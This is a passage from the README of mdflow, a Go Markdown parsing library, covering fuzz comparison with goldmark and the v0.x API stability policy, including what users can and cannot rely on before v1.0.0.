exposes `FuzzGoldmarkCommonMark` and `FuzzGoldmarkGFM`. The comparison
canonicalises known goldmark HTML-dialect quirks. Remaining disagreements
must be listed with a reason in
[`bench/testdata/goldmark-approved-diffs.json`](bench/testdata/goldmark-approved-diffs.json)
or [`bench/testdata/goldmark-gfm-approved-diffs.json`](bench/testdata/goldmark-gfm-approved-diffs.json).

## API stability (v0.x)

v0.1.0 is the first release, and it is not tagged yet. Until v1.0.0, mdflow is
in initial development. [Semantic Versioning](https://semver.org/spec/v2.0.0.html#spec-item-4)
says a 0.y.z public API is not stable, and [Go module versioning](https://go.dev/doc/modules/version-numbers)
treats v0 the same way. The Go 1 compatibility promise does not apply.

`scripts/api-report.sh` is the compatibility check already in CI. It runs
`gorelease` against each published module's latest tag. While the major
version is 0, an incompatible change is printed and the script still succeeds.
From v1.0.0 the same incompatible change fails the script. Modules with no tag
are skipped, which is every module today.

### What you can rely on

- **Module paths.** Published modules are `github.com/Wenrh2004/mdflow`,
  `github.com/Wenrh2004/mdflow/all`, and each
  `github.com/Wenrh2004/mdflow/extension/<name>` module. They are tagged in
  lockstep (`v0.1.0`, `all/v0.1.0`, `extension/gfm/v0.1.0`, …). `bench` is a
  development module and is not tagged. Packages under `internal/` are not an
  API; another module cannot import them.
- **The v0.1.0 profiles, as released.** `mdflow.New` with
  `rawhtml.WithUnsafeHTML` matches CommonMark 0.31.2 (652/652 examples). The
  default profile parses that syntax and escapes recognised raw HTML.
  `mdflow.New(mdflow.WithExtensions(gfm.GFM))` matches the 670 enabled
  examples of the pinned GFM 0.29 suite (`extension/gfm/testdata`, cmark-gfm
  `0.29.0.gfm.13`) and selects GFM 0.29 emphasis. `all.New` keeps CommonMark
  nested strong spans. Those suites are tests in this tree.
- **The v0.1.0 safety split.** Recognised raw HTML is escaped unless
  `rawhtml.WithUnsafeHTML` or `rawhtml.WithFilteredHTML` is set. Link and
  image schemes pass through unless `WithSafeLinks` or `WithURLPolicy` is
  set.
- **Committed results of a given build.** `HTML`, `Render`, `Stream.Finish`,
  `Writer.Close`, and `Events` are the results to depend on. Chunk boundaries
  do not change them. `Stream.Provisional` and `SpeculativeTail` are previews
  of the open tail.
- **A recorded changelog.** API and behaviour changes between v0 releases are
  listed in [CHANGELOG.md](CHANGELOG.md). Read it before moving from one v0
  tag to another.

### What you cannot rely on before v1.0.0

- **A stable exported API.** Any v0 release, including a patch, may rename,
  remove, or change exported identifiers, options, event fields, and the
  extension-author types in `parser`, `renderer`, and `token`.
  `scripts/api-report.sh` reports that and does not fail the build. Starting
  at v1.0.0, an incompatible change fails that check and needs a new major
  version.
- **A frozen minimum Go version.** Every module currently declares
  `go 1.26.0`. Changing that directive is still open in issue #14.
- **`internal/`, `bench/`, `docs/specs/`, `internal/generate`, unexported
  names, and test helpers.**
- **Preview bytes.** `Stream.Provisional`, `SpeculativeTail`, and provisional
  `PatchStream` batches can change without an API break. Depend on the
  committed result.
- **Extension markup outside the two pins.** GitHub alerts, footnotes, Memos
  math, hashtags, typography, wiki resources, and CJK-friendly behaviour
  follow the READMEs and tests in the tag you import. A later v0 release may
  change that markup.
- **Performance numbers, allocation counts, and binary size.**
- **Within-document parallelism.** No such API ships in v0.1.0. A `Parser` is
  immutable and safe to share, and a server runs one document per goroutine.
- **Open issues as a release plan.** Check the [changelog](CHANGELOG.md)
  for the features included in a particular release.

Importing `@v0.1.0` works after the tags are pushed. Until then the version
does not exist on the module proxy.

## License

MIT
